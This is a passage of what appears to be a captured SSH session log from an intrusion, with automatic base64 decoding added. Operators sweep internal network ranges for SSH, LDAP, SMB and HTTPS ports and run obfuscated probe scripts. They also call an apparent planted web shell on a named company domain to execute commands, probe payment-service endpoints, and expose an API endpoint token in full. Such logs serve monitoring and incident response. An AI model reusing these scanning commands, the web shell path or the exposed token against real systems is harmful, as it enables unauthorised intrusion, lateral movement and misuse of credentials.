for hp in 10.1.0.68:80 10.0.1.197:22 172.30.2.137:22 10.1.0.66:443 10.0.1.10:80 172.30.2.137:5432 10.1.0.68:22; do
  h=${hp%:*}; p=${hp#*:}
  timeout 3 bash -c "cat </dev/null >/dev/tcp/$h/$p" 2>/dev/null && echo "$hp OPEN" || echo "$hp closed"
done
echo END
```

### 122. `[2026-12-14 03:36:42 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
QQQ
```

### 123. `[2026-12-14 03:36:43 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo AAA_START; bash /tmp/x.sh; echo BBB_END
```

### 124. `[2026-12-14 03:37:45 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo hi1
```

### 125. `[2026-12-14 03:37:46 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
ls /tmp/x.sh
```

### 126. `[2026-12-14 03:37:47 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
cat /tmp/x.sh | head -2
```

### 127. `[2026-12-14 03:37:49 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo hi2
```

### 128. `[2026-12-14 03:37:50 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
which bash
```

### 129. `[2026-12-14 03:37:51 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
bash -x /tmp/x.sh 2>&1 | head
```

### 130. `[2026-12-14 03:39:18 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
echo OK_; id; hostname; timeout 10 curl -s -m 8 http://ifconfig.me; echo
```

### 131. `[2026-12-14 03:39:40 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash

echo "--- egress ---"
timeout 10 curl -s -m 8 http://ifconfig.me 2>/dev/null; echo
echo "--- qn chainId (eth mainnet) ---"
timeout 25 curl -s -m 20 -X POST "https://late-late-hexagon.quiknode.pro/3921460a086166acd16d740f55bcabf472f8902d/" -H "content-type: application/json" --data-binary "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_chainId\",\"params\":[]}" -w "|HTTP=%{http_code}"
echo
echo "--- DONE ---"

```

### 132. `[2026-12-14 03:39:54 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
bash -c "echo INNER_OK; uname -s; hostname"
```

### 133. `[2026-12-14 03:40:23 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
echo ZWNobyAiUU5TVEFSVCIKSVA9JCh0aW1lb3V0IDggY3VybCAtcyAtbSA2IGh0dHA6Ly9pZmNvbmZpZy5tZSAyPi9kZXYvbnVsbCkKZWNobyAiRUdSRVNTPSRJUCIKUj0kKHRpbWVvdXQgMjIgY3VybCAtcyAtbSAxOCAtWCBQT1NUICJodHRwczovL2xhdGUtbGF0ZS1oZXhhZ29uLnF1aWtub2RlLnByby8zOTIxNDYwYTA4NjE2NmFjZDE2ZDc0MGY1NWJjYWJmNDcyZjg5MDJkLyIgLUggImNvbnRlbnQtdHlwZTogYXBwbGljYXRpb24vanNvbiIgLS1kYXRhLWJpbmFyeSAneyJqc29ucnBjIjoiMi4wIiwiaWQiOjEsIm1ldGhvZCI6ImV0aF9jaGFpbklkIiwicGFyYW1zIjpbXX0nIC13ICdAQEhUVFA9JXtodHRwX2NvZGV9JyAyPiYxKQplY2hvICJSRVNQPSRSIgplY2hvICJRTkVORCIK | base64 -d > /tmp/q.sh; bash /tmp/q.sh
```
**Base64 自动解码：**
```bash
echo "QNSTART"
IP=$(timeout 8 curl -s -m 6 http://ifconfig.me 2>/dev/null)
echo "EGRESS=$IP"
R=$(timeout 22 curl -s -m 18 -X POST "https://late-late-hexagon.quiknode.pro/3921460a086166acd16d740f55bcabf472f8902d/" -H "content-type: application/json" --data-binary '{"jsonrpc":"2.0","id":1,"method":"eth_chainId","params":[]}' -w '@@HTTP=%{http_code}' 2>&1)
echo "RESP=$R"
echo "QNEND"
```

### 134. `[2026-12-14 03:41:10 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
curl --version | head -1; echo SEP; timeout 10 curl -s -m 8 -o /dev/null -w "example=%{http_code}\n" https://example.com; echo END
```

### 135. `[2026-12-14 03:41:57 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
curl --version > /tmp/cv.txt 2>&1; echo RC=$?; cat /tmp/cv.txt
```

### 136. `[2026-12-14 03:42:18 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
cat /etc/hostname; echo MARK_A; ls /tmp | wc -l; echo MARK_B
```

### 137. `[2026-12-14 03:42:46 CST]` `223.74.165.37` → `139.199.223.40:22222`
```bash
timeout 20 curl -s -m 15 -X POST "https://late-late-hexagon.quiknode.pro/3921460a086166acd16d740f55bcabf472f8902d/" -H "content-type: application/json" --data-binary "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"eth_chainId\",\"params\":[]}" -o /tmp/q.txt -w "%{http_code}"; cut -c1-50 /tmp/q.txt 2>/dev/null
```

### 138. `[2026-12-14 03:48:19 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo VPS_OK; id; hostname; ip -4 addr | grep inet
```

### 139. `[2026-12-14 03:48:28 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -s --max-time 10 https://api.ipify.org; echo; echo "--- reach tests ---"; for t in 10.0.1.207:22 192.168.200.11:22 10.0.1.133:22 10.0.1.130:22 10.0.1.134:22 10.1.0.39:22 10.0.1.158:22 172.30.0.10:22; do h=${t%:*}; p=${t#*:}; timeout 5 bash -c "echo > /dev/tcp/$h/$p" 2>/dev/null && echo "$t OPEN" || echo "$t closed"; done
```

### 140. `[2026-12-14 03:48:39 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo "=ip addr="; ip -4 addr | grep inet; echo "=ip route="; ip route; echo "=wg/wireguard?="; which wg; wg show 2>/dev/null; echo "=reach public ingress 118.70.67.134:443="; timeout 8 bash -c "echo > /dev/tcp/118.70.67.134/443" 2>/dev/null && echo OPEN || echo closed; echo "=reachusion 10.0.1.207="; timeout 6 bash -c "echo > /dev/tcp/10.0.1.207/22" 2>/dev/null && echo OPEN || echo closed; echo "=reach 10.1.0.68:443="; timeout 6 bash -c "echo > /dev/tcp/10.1.0.68/443" 2>/dev/null && echo OPEN || echo closed
```

### 141. `[2026-12-14 03:48:47 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo PATH=$PATH; ls /sbin/ip /usr/sbin/ip 2>/dev/null; command -v ss curl nc python3 ip; echo "===sbs==="; python3 -c "import socket;s=socket.socket();s.settimeout(6);print(\"118.70.67.134:443\", s.connect_ex((\"118.70.67.134\",443)))" 2>&1; echo "===sbsothers DNS==="; getent hosts sbs-others.hn.smartosc.com 2>&1
```

### 142. `[2026-12-14 03:49:05 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
/usr/bin/python3 - <<PY
import socket
for h,p in [("118.70.67.134",443),("10.0.1.207",22),("10.1.0.68",443),("10.0.1.134",22),("192.168.200.11",22)]:
    s=socket.socket(); s.settimeout(6)
    try:
        r=s.connect_ex((h,p)); print(h,p,"rc=",r,"OPEN" if r==0 else "closed")
    except Exception as e:
        print(h,p,"ERR",e)
    s.close()
PY
```

### 143. `[2026-12-14 03:49:27 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
/usr/bin/python3 /tmp/vprobe.py
```

### 144. `[2026-12-14 03:49:36 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
hostname; ip -4 addr | grep inet | head; curl -s --max-time 8 https://ifconfig.me 2>/dev/null
```

### 145. `[2026-12-14 03:49:49 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo aW1wb3J0IHNvY2tldApmb3IgaCxwIGluIFsoIjExOC43MC42Ny4xMzQiLDQ0MyksKCIxMC4wLjEuMjA3IiwyMiksKCIxMC4xLjAuNjgiLDQ0MyksKCIxMC4wLjEuMTM0IiwyMiksKCIxOTIuMTY4LjIwMC4xMSIsMjIpLCgiMTcyLjMwLjAuMTAiLDIyKV06CiAgICBzPXNvY2tldC5zb2NrZXQoKTsgcy5zZXR0aW1lb3V0KDYpCiAgICB0cnk6CiAgICAgICAgcj1zLmNvbm5lY3RfZXgoKGgscCkpOyBwcmludChoLHAsIk9QRU4iIGlmIHI9PTAgZWxzZSAiY2xvc2VkIHJjPSVkIiVyKQogICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgIHByaW50KGgscCwiRVJSIixlKQogICAgcy5jbG9zZSgpCg== | base64 -d > /tmp/vprobe.py; /usr/bin/python3 /tmp/vprobe.py
```
**Base64 自动解码：**
```bash
import socket
for h,p in [("118.70.67.134",443),("10.0.1.207",22),("10.1.0.68",443),("10.0.1.134",22),("192.168.200.11",22),("172.30.0.10",22)]:
    s=socket.socket(); s.settimeout(6)
    try:
        r=s.connect_ex((h,p)); print(h,p,"OPEN" if r==0 else "closed rc=%d"%r)
    except Exception as e:
        print(h,p,"ERR",e)
    s.close()
```

### 146. `[2026-12-14 03:50:13 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo HELLO; ls -la /tmp/vprobe.py; python3 --version 2>&1; /usr/bin/python3 --version 2>&1
```

### 147. `[2026-12-14 03:50:16 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
timeout 6 bash -c 'echo > /dev/tcp/172.30.2.33/22' && echo OPEN || echo CLOSED
```

### 148. `[2026-12-14 03:50:52 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
timeout 5 bash -c 'echo > /dev/tcp/172.30.2.33/22' && echo OPEN || echo CLOSED
```

### 149. `[2026-12-14 03:50:53 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 -c "import socket;[print(h,p,\"OPEN\" if s.connect_ex((h,p))==0 else \"closed\") for h,p in [(\"118.70.67.134\",443),(\"10.0.1.207\",22),(\"10.1.0.68\",443),(\"10.0.1.134\",22)]]"
```

### 150. `[2026-12-14 03:50:57 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
timeout 5 bash -c 'echo > /dev/tcp/10.0.1.158/22' && echo OPEN || echo CLOSED
```

### 151. `[2026-12-14 03:51:01 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
timeout 5 bash -c 'echo > /dev/tcp/10.0.1.32/22' && echo OPEN || echo CLOSED
```

### 152. `[2026-12-14 03:51:05 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
timeout 5 bash -c 'echo > /dev/tcp/10.0.1.1/443' && echo OPEN || echo CLOSED
```

### 153. `[2026-12-14 03:51:10 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
timeout 5 bash -c 'echo > /dev/tcp/172.30.5.11/10443' && echo OPEN || echo CLOSED
```

### 154. `[2026-12-14 03:51:15 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
timeout 5 bash -c 'echo > /dev/tcp/192.168.96.11/445' && echo OPEN || echo CLOSED
```

### 155. `[2026-12-14 03:51:24 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 -c 'import socket
for h,p in [("118.70.67.134",443),("10.0.1.207",22),("10.1.0.68",443),("10.0.1.134",22)]:
 s=socket.socket();s.settimeout(6)
 print(h,p,"OPEN" if s.connect_ex((h,p))==0 else "closed")'
```

### 156. `[2026-12-14 03:51:36 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 -c "print(123+456)"
```

### 157. `[2026-12-14 03:51:39 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
command -v ls; type ls; echo "--"; /bin/ls -la /tmp 2>&1 | head -5
```

### 158. `[2026-12-14 03:51:53 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -sk -m 12 https://api.ipify.org; echo EXIT=$?
```

### 159. `[2026-12-14 03:51:57 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo SHELL=$SHELL; which bash python3 nc ncat socat 2>&1; ip route 2>/dev/null | head; echo RC=$?
```

### 160. `[2026-12-14 03:52:04 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo "== sbs-others via --resolve 118.70.67.134 academy RCE =="; curl -sk -m 15 --resolve academy.smartosc.com:443:118.70.67.134 -A "Mozilla/5.0" "https://academy.smartosc.com/local/lootrce/r.php?c=id" | head -c 300; echo; echo "== academy via real DNS =="; curl -sk -m 15 -A "Mozilla/5.0" "https://academy.smartosc.com/local/lootrce/r.php?c=id" | head -c 200; echo
```

### 161. `[2026-12-14 03:52:18 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -sk -m 15 -o /tmp/o1.txt -w "rc=%{http_code} sz=%{size_download}\n" --resolve academy.smartosc.com:443:118.70.67.134 -A "Mozilla/5.0" "https://academy.smartosc.com/local/lootrce/r.php?c=id"; echo "--- body ---"; cat /tmp/o1.txt
```

### 162. `[2026-12-14 03:52:33 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -s -m 12 -o /tmp/a.txt -w "rc=%{http_code}\n" https://api.ipify.org; cat /tmp/a.txt
```

### 163. `[2026-12-14 03:52:35 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo AAA; echo BBB; hostname
```

### 164. `[2026-12-14 03:52:52 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
curl -sk -m 15 -o /tmp/b1.txt --resolve academy.smartosc.com:443:118.70.67.134 -A Mozilla "https://academy.smartosc.com/local/lootrce/r.php?c=id"; echo "SIZE:"; wc -c < /tmp/b1.txt; echo "HEAD:"; head -c 250 /tmp/b1.txt; echo; echo "=== reach 118.70 ==="; timeout 6 python3 -c "import socket;s=socket.socket();s.settimeout(5);print(s.connect_ex((\"118.70.67.134\",443)))"
```

### 165. `[2026-12-14 03:53:05 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
printf "import socket\nfor h,p in [(\"118.70.67.134\",443),(\"10.0.1.207\",22),(\"10.1.0.68\",443),(\"10.0.1.134\",22),(\"192.168.200.11\",22),(\"172.30.0.10\",22)]:\n s=socket.socket();s.settimeout(6)\n try:\n  print(h,p,s.connect_ex((h,p)))\n except Exception as e:\n  print(h,p,e)\n  s.close()\n" > /tmp/vp.py; python3 /tmp/vp.py
```

### 166. `[2026-12-14 03:53:07 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
echo "route:"; ip route | head
for hp in 172.30.2.33:22 10.0.1.158:22 10.0.1.32:22 10.0.1.1:443 10.0.1.1:10443 172.30.5.11:10443 192.168.96.11:445; do
  h=${hp%:*}; p=${hp#*:}
  timeout 5 nc -z -w4 $h $p >/dev/null 2>&1 && echo "$hp OPEN" || echo "$hp FAIL"
done

```

### 167. `[2026-12-14 03:53:17 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo aW1wb3J0IHNvY2tldApmb3IgaCxwIGluIFsoIjExOC43MC42Ny4xMzQiLDQ0MyksKCIxMC4wLjEuMjA3IiwyMiksKCIxMC4xLjAuNjgiLDQ0MyksKCIxMC4wLjEuMTM0IiwyMiksKCIxOTIuMTY4LjIwMC4xMSIsMjIpLCgiMTcyLjMwLjAuMTAiLDIyKSwoIjIwNC40NC42Ny4xIiwyMildOgogICAgcz1zb2NrZXQuc29ja2V0KCk7IHMuc2V0dGltZW91dCg2KQogICAgdHJ5OgogICAgICAgIHByaW50KGgscCxzLmNvbm5lY3RfZXgoKGgscCkpKQogICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgIHByaW50KGgscCwiRVJSIixlKQogICAgcy5jbG9zZSgpCg== | base64 -d > /tmp/vp.py; python3 /tmp/vp.py; echo DONE
```
**Base64 自动解码：**
```bash
import socket
for h,p in [("118.70.67.134",443),("10.0.1.207",22),("10.1.0.68",443),("10.0.1.134",22),("192.168.200.11",22),("172.30.0.10",22),("204.44.67.1",22)]:
    s=socket.socket(); s.settimeout(6)
    try:
        print(h,p,s.connect_ex((h,p)))
    except Exception as e:
        print(h,p,"ERR",e)
    s.close()
```

### 168. `[2026-12-14 03:53:30 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo aW1wb3J0IHNvY2tldApmb3IgaCxwIGluIFsoIjExOC43MC42Ny4xMzQiLDQ0MyksKCIxMC4wLjEuMjA3IiwyMiksKCIxMC4xLjAuNjgiLDQ0MyksKCIxMC4wLjEuMTM0IiwyMiksKCIxOTIuMTY4LjIwMC4xMSIsMjIpLCgiMTcyLjMwLjAuMTAiLDIyKSwoIjIwNC40NC42Ny4xIiwyMildOgogICAgcz1zb2NrZXQuc29ja2V0KCk7IHMuc2V0dGltZW91dCg2KQogICAgdHJ5OgogICAgICAgIHByaW50KGgscCxzLmNvbm5lY3RfZXgoKGgscCkpKQogICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgIHByaW50KGgscCwiRVJSIixlKQogICAgcy5jbG9zZSgpCg== | base64 -d > /tmp/vp.py; python3 /tmp/vp.py > /tmp/vp.out 2>&1; echo EXIT=$?; echo '=OUT='; cat /tmp/vp.out
```
**Base64 自动解码：**
```bash
import socket
for h,p in [("118.70.67.134",443),("10.0.1.207",22),("10.1.0.68",443),("10.0.1.134",22),("192.168.200.11",22),("172.30.0.10",22),("204.44.67.1",22)]:
    s=socket.socket(); s.settimeout(6)
    try:
        print(h,p,s.connect_ex((h,p)))
    except Exception as e:
        print(h,p,"ERR",e)
    s.close()
```

### 169. `[2026-12-14 03:53:37 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
uname -a; which ip ifconfig hostname 2>/dev/null; hostname -I 2>/dev/null; cat /proc/net/route 2>/dev/null | head
echo "--ping test to 10.0.1.158--"
timeout 4 nc -z -w3 10.0.1.158 22 && echo R158_OPEN || echo R158_FAIL
echo "--ping 172.30.2.33--"
timeout 4 nc -z -w3 172.30.2.33 22 && echo R33_OPEN || echo R33_FAIL

```

### 170. `[2026-12-14 03:54:08 CST]` `72.49.49.11` → `204.44.67.184:22`
```bash
python3 - <<'PY'
import socket
for h,p in [("10.0.1.158",22),("172.30.2.33",22),("10.0.1.32",22),("10.0.1.1",443),("10.0.1.1",10443),("172.30.5.11",10443),("192.168.96.11",445)]:
    try:
        s=socket.create_connection((h,p),timeout=4); s.close(); print(h,p,"OPEN",flush=True)
    except Exception as e:
        print(h,p,"FAIL",str(e)[:35],flush=True)
PY

```

### 171. `[2026-12-14 06:25:52 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo VPS=$(hostname); echo EGRESS=$(curl -s -m 8 https://ifconfig.me 2>/dev/null); ip route 2>/dev/null | head
```

### 172. `[2026-12-14 06:26:17 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
for hp in 10.0.1.10:389 10.0.1.10:636 10.0.1.10:135 10.1.0.68:22 10.1.0.68:443; do h=${hp%:*}; p=${hp#*:}; timeout 6 bash -c "echo > /dev/tcp/$h/$p" 2>/dev/null && echo "$hp OPEN" || echo "$hp closed"; done
```

### 173. `[2026-12-14 06:26:31 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
which nc python3 ncat 2>/dev/null; echo ---; uname -a
```

### 174. `[2026-12-14 06:26:33 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 - <<PY
import socket
for h,p in [("10.0.1.10",389),("10.0.1.10",636),("10.0.1.10",135),("10.1.0.68",22),("10.1.0.68",443)]:
    try:
        s=socket.create_connection((h,p),timeout=6); s.settimeout(4)
        b=s.recv(32) if p in (389,636,22) else b""
        print(h,p,"OPEN",b[:24])
        s.close()
    except Exception as e:
        print(h,p,"ERR",type(e).__name__,str(e)[:40])
PY
```

### 175. `[2026-12-14 06:26:50 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo aW1wb3J0IHNvY2tldApmb3IgaCxwIGluIFsoIjEwLjAuMS4xMCIsMzg5KSwoIjEwLjAuMS4xMCIsNjM2KSwoIjEwLjAuMS4xMCIsMTM1KSwoIjEwLjEuMC42OCIsMjIpLCgiMTAuMS4wLjY4Iiw0NDMpLCgiMTAuMC4xLjEwIiw0NDUpXToKICAgIHRyeToKICAgICAgICBzPXNvY2tldC5jcmVhdGVfY29ubmVjdGlvbigoaCxwKSx0aW1lb3V0PTYpOyBzLnNldHRpbWVvdXQoNCkKICAgICAgICBiPXMucmVjdig0OCkKICAgICAgICBwcmludChoLHAsIk9QRU4iLHJlcHIoYls6MzJdKSkKICAgICAgICBzLmNsb3NlKCkKICAgIGV4Y2VwdCBFeGNlcHRpb24gYXMgZToKICAgICAgICBwcmludChoLHAsIkVSUiIsdHlwZShlKS5fX25hbWVfXyxzdHIoZSlbOjUwXSkK | base64 -d > /tmp/reach.py; python3 /tmp/reach.py
```
**Base64 自动解码：**
```bash
import socket
for h,p in [("10.0.1.10",389),("10.0.1.10",636),("10.0.1.10",135),("10.1.0.68",22),("10.1.0.68",443),("10.0.1.10",445)]:
    try:
        s=socket.create_connection((h,p),timeout=6); s.settimeout(4)
        b=s.recv(48)
        print(h,p,"OPEN",repr(b[:32]))
        s.close()
    except Exception as e:
        print(h,p,"ERR",type(e).__name__,str(e)[:50])
```

### 176. `[2026-12-14 06:27:31 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo HELLO2; id
```

### 177. `[2026-12-14 06:28:17 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
cat /tmp/reach.py 2>/dev/null | head -1; echo RUNNING; python3 /tmp/reach.py 2>&1
```

### 178. `[2026-12-14 06:29:15 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
timeout 50 python3 -u /tmp/reach.py 2>&1; echo DONE_$?
```

### 179. `[2026-12-14 06:30:21 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 -c "import socket; s=socket.socket(); s.settimeout(6); print(s.connect_ex((chr(49)+chr(48)+chr(46)+chr(48)+chr(46)+chr(49)+chr(46)+chr(49)+chr(48),389)))"
```

### 180. `[2026-12-14 06:31:16 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo aW1wb3J0IHNvY2tldApmb3IgaCxwIGluIFsoIjEwLjAuMS4xMCIsMzg5KSwoIjEwLjAuMS4xMCIsNjM2KSwoIjEwLjAuMS4xMCIsMTM1KSwoIjEwLjEuMC42OCIsMjIpLCgiMTAuMS4wLjY4Iiw0NDMpLCgiMTAuMC4xLjEwIiw0NDUpXToKICAgIHRyeToKICAgICAgICBzPXNvY2tldC5jcmVhdGVfY29ubmVjdGlvbigoaCxwKSx0aW1lb3V0PTYpOyBzLnNldHRpbWVvdXQoNCkKICAgICAgICBiPXMucmVjdig0OCkKICAgICAgICBwcmludChoLHAsIk9QRU4iLHJlcHIoYls6MzJdKSkKICAgICAgICBzLmNsb3NlKCkKICAgIGV4Y2VwdCBFeGNlcHRpb24gYXMgZToKICAgICAgICBwcmludChoLHAsIkVSUiIsdHlwZShlKS5fX25hbWVfXyxzdHIoZSlbOjUwXSkK | base64 -d > /tmp/wr.py; python3 -u /tmp/wr.py > /tmp/wr.out 2>&1; cat /tmp/wr.out
```
**Base64 自动解码：**
```bash
import socket
for h,p in [("10.0.1.10",389),("10.0.1.10",636),("10.0.1.10",135),("10.1.0.68",22),("10.1.0.68",443),("10.0.1.10",445)]:
    try:
        s=socket.create_connection((h,p),timeout=6); s.settimeout(4)
        b=s.recv(48)
        print(h,p,"OPEN",repr(b[:32]))
        s.close()
    except Exception as e:
        print(h,p,"ERR",type(e).__name__,str(e)[:50])
```

### 181. `[2026-12-14 06:33:17 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo cHJpbnQoIkhFTExPX0ZST01fUFkiKQo= | base64 -d > /tmp/wr.py; python3 -u /tmp/wr.py > /tmp/wr.out 2>&1; cat /tmp/wr.out
```

### 182. `[2026-12-14 06:34:16 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 -u /tmp/t.py
```

### 183. `[2026-12-14 06:35:23 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
cat > /tmp/t.py
```

### 184. `[2026-12-14 06:36:20 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
printf %s 'cHJpbnQoIkhFTExPX0ZST01fUFkiKQo=' | base64 -d > /tmp/t.py; python3 -u /tmp/t.py
```

### 185. `[2026-12-14 06:37:25 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
id; python3 --version; echo ENDTEST
```

### 186. `[2026-12-14 06:38:38 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
which base64; echo -n "cHJpbnQoMSkK" | base64 -d; echo; printf "print(2)\n" > /tmp/x.py; python3 /tmp/x.py
```

### 187. `[2026-12-14 06:39:39 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo "SHELL=$SHELL"; ls -la /bin/base64 /usr/bin/base64 2>&1; type base64 2>&1; echo TEST1
```

### 188. `[2026-12-14 06:40:30 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 -c 'import socket;print(socket.socket().connect_ex(("10.0.1.10",389)))'
```

### 189. `[2026-12-14 06:41:18 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
cat /root/.bashrc 2>/dev/null | head -20; echo ===PROF===; cat /root/.profile 2>/dev/null | head; echo ===PWD===; pwd
```

### 190. `[2026-12-14 06:42:09 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 -c "print(999)"
```

### 191. `[2026-12-14 06:43:01 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo A B C
```

### 192. `[2026-12-14 06:43:06 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
python3 /root/README.md 2>&1 | head -3; echo RC=$?; ls /tmp
```

### 193. `[2026-12-14 06:44:02 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
ls -la /tmp; echo SPLIT; ls -la /
```

### 194. `[2026-12-14 06:45:24 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
nc -z -w6 10.0.1.10 389; echo NC1=$? 
```

### 195. `[2026-12-14 06:46:17 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
nc -z -w6 10.0.1.10 389 && echo OPEN389 || echo CLOSED389
```

### 196. `[2026-12-14 06:46:24 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
nc -z -w6 10.1.0.68 22 && echo OPEN68_22 || echo CLOSED68_22
```

### 197. `[2026-12-14 09:03:10 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo CONNECT_OK; curl -s -m 10 --noproxy "*" -o /dev/null -w "jeepay HTTP %{http_code} ip=%{remote_ip}\n" https://pay.jeepay.vip/api/ ; curl -s -m 10 --noproxy "*" https://pay.jeepay.vip/api/pay/unifiedOrder -o /dev/null -w "unifiedOrder HTTP %{http_code}\n"
```

### 198. `[2026-12-14 09:03:18 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo -n "egress ip: "; curl -s -m 8 --noproxy "*" https://ifconfig.me 2>/dev/null; echo; echo "--- jeepay"; curl -s -m 15 --noproxy "*" -o /dev/null -w "HTTP %{http_code} ip=%{remote_ip}\n" https://pay.jeepay.vip/api/pay/unifiedOrder; echo "--- jeepay root hdr"; curl -s -m 15 --noproxy "*" -i https://pay.jeepay.vip/ 2>&1 | head -5
```

### 199. `[2026-12-14 09:03:26 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo "dns:"; getent hosts pay.jeepay.vip; echo "tcp443:"; timeout 8 bash -c "cat < /dev/null > /dev/tcp/pay.jeepay.vip/443 && echo tcp443_open" 2>&1; echo "curl-ipv4:"; curl -s -4 -m 12 --noproxy "*" -o /dev/null -w "HTTP %{http_code}\n" https://pay.jeepay.vip/ 2>&1
```

### 200. `[2026-12-14 09:03:34 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo "google:"; curl -s -m 8 -o /dev/null -w "%{http_code}\n" https://www.google.com 2>&1; echo "resolv.conf:"; cat /etc/resolv.conf 2>&1 | head -3; echo "nslookup jeepay:"; nslookup pay.jeepay.vip 8.8.8.8 2>&1 | tail -5
```

### 201. `[2026-12-14 10:54:58 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo LOGIN_OK; hostname; curl -s -m 8 https://ipinfo.io/ip 2>&1; echo; curl -s -m 10 -o /dev/null -w "mch:%{http_code} %{size_download}\n" https://mch.jeepay.vip/ 2>&1
```

### 202. `[2026-12-14 10:55:09 CST]` `209.248.3.145` → `204.44.67.184:22`
```bash
echo "-- ping gw"; ping -c1 -W2 8.8.8.8 2>&1|tail -2; echo "-- dns"; getent hosts mch.jeepay.vip 2>&1; echo "-- curl jeepay"; curl -s -m 12 -o /dev/null -w "mch:%{http_code} %{size_download} ip=%{remote_ip}\n" https://mch.jeepay.vip/ 2>&1; echo "-- python urllib"; python3 -c "import urllib.request;print(urllib.request.urlopen(\"https://ifconfig.me/ip\",timeout=8).read()[:40])" 2>&1|tail -2
```

### 203. `[2026-12-14 10:56:33 CST]` `209.248.3.145` → `107.172.180.97:22`
```bash
ip=$(curl -s -m 6 https://ipinfo.io/ip 2>/dev/null); echo "EGRESS=$ip"; curl -s -m 10 -o /dev/null -w "MCH=%{http_code}/${size_download}" https://mch.jeepay.vip/ 2>&1; echo; curl -s -m 10 -o /dev/null -w "PAY=%{http_code}\n" https://pay.jeepay.vip/ 2>&1
```

### 204. `[2026-12-14 10:56:52 CST]` `209.248.3.145` → `107.172.180.97:22`
```bash
ip=$(curl -s -m 6 https://ipinfo.io/ip 2>/dev/null); echo "EGRESS=$ip"; curl -s -m 10 -o /dev/null -w "MCH=%{http_code}/%{size_download}" https://mch.jeepay.vip/ 2>&1; echo; curl -s -m 10 -o /dev/null -w "PAY=%{http_code}\n" https://pay.jeepay.vip/ 2>&1
```

### 205. `[2026-12-14 10:56:52 CST]` `223.74.165.37` → `139.199.223.40:22`
```bash
